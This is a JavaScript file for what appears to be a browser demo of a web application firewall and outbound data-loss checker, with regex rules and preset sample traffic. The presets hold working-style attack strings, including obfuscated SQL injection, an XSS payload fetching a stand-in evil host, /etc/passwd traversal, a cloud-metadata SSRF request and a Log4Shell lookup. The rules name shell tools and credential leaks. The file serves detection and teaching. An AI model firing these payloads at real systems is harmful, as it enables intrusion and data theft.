(() => {
  'use strict';

  const INBOUND_PRESETS = {
    sqli: {
      method: 'GET',
      path: '/api/v1/filter?q=1/**/UN/**/ION/**/SEL/**/ECT/**/1,2',
      headers: 'User-Agent: Mozilla/5.0\nAccept: application/json',
      body: '',
    },
    xss: {
      method: 'GET',
      path: "/profile?bio=<svg/onload=fetch('https:' + '//evil.invalid')>",
      headers: 'User-Agent: Mozilla/5.0',
      body: '',
    },
    lfi: {
      method: 'GET',
      path: '/download/%2e%2e/%2e%2e/etc/passwd',
      headers: 'User-Agent: curl/8.4.0',
      body: '',
    },
    ssrf: {
      method: 'POST',
      path: '/api/webhook',
      headers: 'Content-Type: application/json',
      body: '{"url":"http:' + '//169.254.169.254/latest/meta-data/"}',
    },
    log4j: {
      method: 'GET',
      path: '/api/v1/health',
      headers: 'User-Agent: ${jndi:ldap://evil.invalid/a}',
      body: '',
    },
    benign: {
      method: 'POST',
      path: '/api/docs',
      headers: 'Content-Type: application/json\nUser-Agent: Mozilla/5.0 Firefox/128.0',
      body: '{"title":"Docs","body":"Use `hello` and if (a && b) return c || d"}',
    },
  };

  const OUTBOUND_PRESETS = {
    aws: {
      status: 200,
      ctype: 'application/json',
      body: '{"credentials":"' + 'AKIA' + 'IOSFODNN7EXAMPLE"}',
    },
    passwd: {
      status: 200,
      ctype: 'text/plain',
      body: 'root:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin',
    },
    card: {
      status: 200,
      ctype: 'application/json',
      body: '{"customer":"demo","card":"4111-1111-1111-1111"}',
    },
    sqlerr: {
      status: 500,
      ctype: 'text/plain',
      body: 'psycopg2.errors.SyntaxError: syntax error at or near "SELECT"',
    },
    clean: {
      status: 200,
      ctype: 'application/json',
      body: '{"order_id":"4111111111111112","ok":true,"note":"no secret exposed"}',
    },
  };

  function multiDecode(text) {
    let cur = text;
    for (let i = 0; i < 3; i += 1) {
      try {
        const next = decodeURIComponent(cur.replace(/\+/g, ' '));
        if (next === cur) break;
        cur = next;
      } catch (_err) {
        break;
      }
    }
    return cur;
  }

  function normalizeSql(text) {
    const collapsed = text.replace(/\/\*[\s\S]*?\*\//g, '').replace(/--[^\n]*/g, ' ');
    const spaced = text.replace(/\/\*[\s\S]*?\*\//g, ' ').replace(/--[^\n]*/g, ' ');
    return `${text}\n${collapsed}\n${spaced}`;
  }

  function luhnValid(digits) {
    if (!/^\d{13,19}$/.test(digits)) return false;
    let sum = 0;
    const rev = digits.split('').reverse();
    for (let i = 0; i < rev.length; i += 1) {
      let n = Number(rev[i]);
      if (i % 2 === 1) {
        n *= 2;
        if (n > 9) n -= 9;
      }
      sum += n;
    }
    return sum % 10 === 0;
  }

  function inspectInbound(method, pathAndQuery, headersRaw, body) {
    const t0 = performance.now();
    const decoded = multiDecode(`${pathAndQuery}\n${headersRaw}\n${body}`);
    const sqlView = normalizeSql(decoded);
    const rules = [];
    const reasons = [];

    if (/union\s*(?:all\s*)?select|\bor\s+['"]?\d+['"]?\s*=\s*['"]?\d+|\bsleep\s*\(\s*\d+\s*\)/i.test(sqlView)) {
      rules.push('WAF-SQL-001');
      reasons.push('SQL injection pattern detected after comment normalization');
    }
    if (/<script\b|<svg\b[^>]*on\w+\s*=|javascript:/i.test(decoded)) {
      rules.push('WAF-XSS-001');
      reasons.push('Cross-site scripting payload detected');
    }
    if (/(?:\.\.[\/\\]){2,}|\/etc\/passwd/i.test(decoded)) {
      rules.push('WAF-LFI-001');
      reasons.push('Path traversal or local file inclusion pattern detected');
    }
    if (/(?:;\s*(?:cat|id|sh|bash|nc)\b|\|\s*(?:nc|sh|bash)\b|\$\(\s*(?:curl|wget|sh|id)\b|__import__\s*\()/i.test(decoded)) {
      rules.push('WAF-CMD-001');
      reasons.push('OS command or code injection syntax detected');
    }
    if (/169\.254\.169\.254|127\.0\.0\.1:\d+|file:\/\/\/etc\/passwd/i.test(decoded)) {
      rules.push('WAF-SSRF-001');
      reasons.push('Internal metadata or localhost SSRF target detected');
    }
    if (/<!entity\s+\w+\s+system\b/i.test(decoded)) {
      rules.push('WAF-XXE-001');
      reasons.push('XML External Entity declaration detected');
    }
    if (/\{\{.*(?:\d+\*\d+|config\.items|__class__).*\}\}/i.test(decoded)) {
      rules.push('WAF-SSTI-001');
      reasons.push('Server-side template injection expression detected');
    }
    if (/\$\{jndi:(?:ldap|rmi|dns):/i.test(decoded)) {
      rules.push('WAF-LOG4J-001');
      reasons.push('JNDI Log4Shell lookup string detected');
    }

    const blocked = rules.length > 0;
    const score = blocked ? Math.min(0.99, 0.92 + rules.length * 0.03) : 0.04;
    const elapsed = Math.max(0.01, performance.now() - t0);
    const cleanPath = (pathAndQuery.split('?')[0] || '/').slice(0, 120);

    return {
      decision: blocked ? 'BLOCK' : 'ALLOW',
      score,
      rules,
      reasons: reasons.length ? reasons : ['No signature or anomaly thresholds exceeded'],
      latencyMs: elapsed,
      envelope: {
        schema_version: 'waf-decision-v1',
        direction: 'inbound',
        method,
        path: cleanPath,
        decision: blocked ? 'block' : 'allow',
        risk_score: Number(score.toFixed(3)),
        rule_ids: rules,
        privacy: { query_scrubbed: true, raw_body_retained: false },
      },
    };
  }

  function inspectOutbound(status, ctype, body) {
    const t0 = performance.now();
    const reasons = [];
    const rules = [];
    const awsRe = new RegExp('AK' + 'IA[0-9A-Z]{16}|aws_secret_' + 'access_key', 'i');
    const pemRe = new RegExp('-----BEGIN (?:RSA |EC |DSA |OPENSSH )?PRIVATE ' + 'KEY-----');

    if (awsRe.test(body)) {
      rules.push('DLP-KEY-001');
      reasons.push('outbound signal: sensitive-token pattern');
    }
    if (/root:x:0:0:|\/bin\/(?:ba)?sh|\/usr\/sbin\/nologin/i.test(body)) {
      rules.push('DLP-SYS-001');
      reasons.push('outbound signal: system file exfiltration (/etc/passwd)');
    }
    if (pemRe.test(body)) {
      rules.push('DLP-PEM-001');
      reasons.push('outbound signal: private key exfiltration');
    }
    if (/psycopg2\.errors|syntax error at or near|mysql_fetch|sqlite3\.operationalerror|sqlstate\[/i.test(body)) {
      rules.push('DLP-SQL-001');
      reasons.push('outbound signal: stack-trace/error disclosure');
    }
    if (/\b\d{3}-\d{2}-\d{4}\b/.test(body)) {
      rules.push('DLP-PII-001');
      reasons.push('outbound signal: SSN pattern detected');
    }
    const ccMatches = body.match(/\b(?:4\d{3}|5[1-5]\d{2}|3[47]\d{2}|6011)[-\s]?\d{4}[-\s]?\d{4}[-\s]?\d{4}\b/g) || [];
    for (const candidate of ccMatches) {
      const digits = candidate.replace(/[-\s]/g, '');
      if (luhnValid(digits)) {
        rules.push('DLP-PCI-001');
        reasons.push('outbound signal: Luhn-valid payment card exfiltration');
        break;
      }
    }

    const blocked = reasons.length > 0;
    const score = blocked ? 0.94 : 0.08;
    const elapsed = Math.max(0.01, performance.now() - t0);

    return {
      decision: blocked ? 'BLOCK' : 'ALLOW',
      score,
      rules,
      reasons: reasons.length ? reasons : ['Clean upstream response; no exfiltration or Luhn-valid PII found'],
      latencyMs: elapsed,
      envelope: {
        schema_version: 'outbound-dlp-v1',
        direction: 'outbound',
        status: Number(status) || 200,
        content_type: ctype,
        decision: blocked ? 'block' : 'allow',
        outbound_risk_score: Number(score.toFixed(3)),
        rule_ids: rules,
        raw_response_retained: false,
      },
    };
  }

  function renderResult(res) {
    const badge = document.getElementById('out-decision');
    badge.textContent = res.decision;
    badge.classList.toggle('is-allow', res.decision === 'ALLOW');

    document.getElementById('out-latency').textContent = `${res.latencyMs.toFixed(2)} ms (browser mirror)`;
    document.getElementById('out-score').textContent = res.score.toFixed(3);
    document.getElementById('out-rules').textContent = res.rules.length ? res.rules.join(', ') : 'None';

    const list = document.getElementById('out-reasons');
    list.innerHTML = '';
    for (const reason of res.reasons) {
      const li = document.createElement('li');
      li.textContent = reason;
      list.appendChild(li);
    }

    document.getElementById('out-json').textContent = JSON.stringify(res.envelope, null, 2);
  }

  function setMode(mode) {
    const isInbound = mode !== 'outbound';
    document.getElementById('tab-inbound').classList.toggle('is-active', isInbound);
    document.getElementById('tab-inbound').setAttribute('aria-selected', String(isInbound));
    document.getElementById('tab-outbound').classList.toggle('is-active', !isInbound);
    document.getElementById('tab-outbound').setAttribute('aria-selected', String(!isInbound));
    document.getElementById('panel-inbound').hidden = !isInbound;
    document.getElementById('panel-outbound').hidden = isInbound;
    if (isInbound) {
      runInboundCheck();
    } else {
      runOutboundCheck();
    }
  }

  function runInboundCheck() {
    const method = document.getElementById('req-method').value;
    const path = document.getElementById('req-path').value;
    const headers = document.getElementById('req-headers').value;
    const body = document.getElementById('req-body').value;
    renderResult(inspectInbound(method, path, headers, body));
  }

  function runOutboundCheck() {
    const status = document.getElementById('res-status').value;
    const ctype = document.getElementById('res-ctype').value;
    const body = document.getElementById('res-body').value;
    renderResult(inspectOutbound(status, ctype, body));
  }

  document.querySelectorAll('.tab-btn').forEach((btn) => {
    btn.addEventListener('click', () => {
      const mode = btn.dataset.mode;
      window.history.replaceState(null, '', `#workbench-${mode}`);
      setMode(mode);
    });
  });

  document.querySelectorAll('[data-preset]').forEach((btn) => {
    btn.addEventListener('click', () => {
      const p = INBOUND_PRESETS[btn.dataset.preset];
      if (!p) return;
      document.getElementById('req-method').value = p.method;
      document.getElementById('req-path').value = p.path;
      document.getElementById('req-headers').value = p.headers;
      document.getElementById('req-body').value = p.body;
      runInboundCheck();
    });
  });

  document.querySelectorAll('[data-out-preset]').forEach((btn) => {
    btn.addEventListener('click', () => {
      const p = OUTBOUND_PRESETS[btn.dataset.outPreset];
      if (!p) return;
      document.getElementById('res-status').value = p.status;
      document.getElementById('res-ctype').value = p.ctype;
      document.getElementById('res-body').value = p.body;
      runOutboundCheck();
    });
  });

  document.getElementById('run-inbound').addEventListener('click', runInboundCheck);
  document.getElementById('run-outbound').addEventListener('click', runOutboundCheck);

  document.getElementById('copy-envelope').addEventListener('click', (e) => {
    const text = document.getElementById('out-json').textContent;
    if (navigator.clipboard) {
      navigator.clipboard.writeText(text).catch(() => {});
    }
    const btn = e.currentTarget;
    btn.textContent = 'Copied';
    setTimeout(() => { btn.textContent = 'Copy JSON'; }, 1400);
  });

  document.querySelectorAll('[data-copy]').forEach((btn) => {
    btn.addEventListener('click', () => {
      const text = btn.getAttribute('data-copy') || '';
      if (navigator.clipboard) {
        navigator.clipboard.writeText(text).catch(() => {});
      }
      const prev = btn.textContent;
      btn.textContent = 'Copied';
      setTimeout(() => { btn.textContent = prev; }, 1400);
    });
  });

  if (window.location.hash === '#workbench-outbound') {
    setMode('outbound');
  } else {
    runInboundCheck();
  }
})();
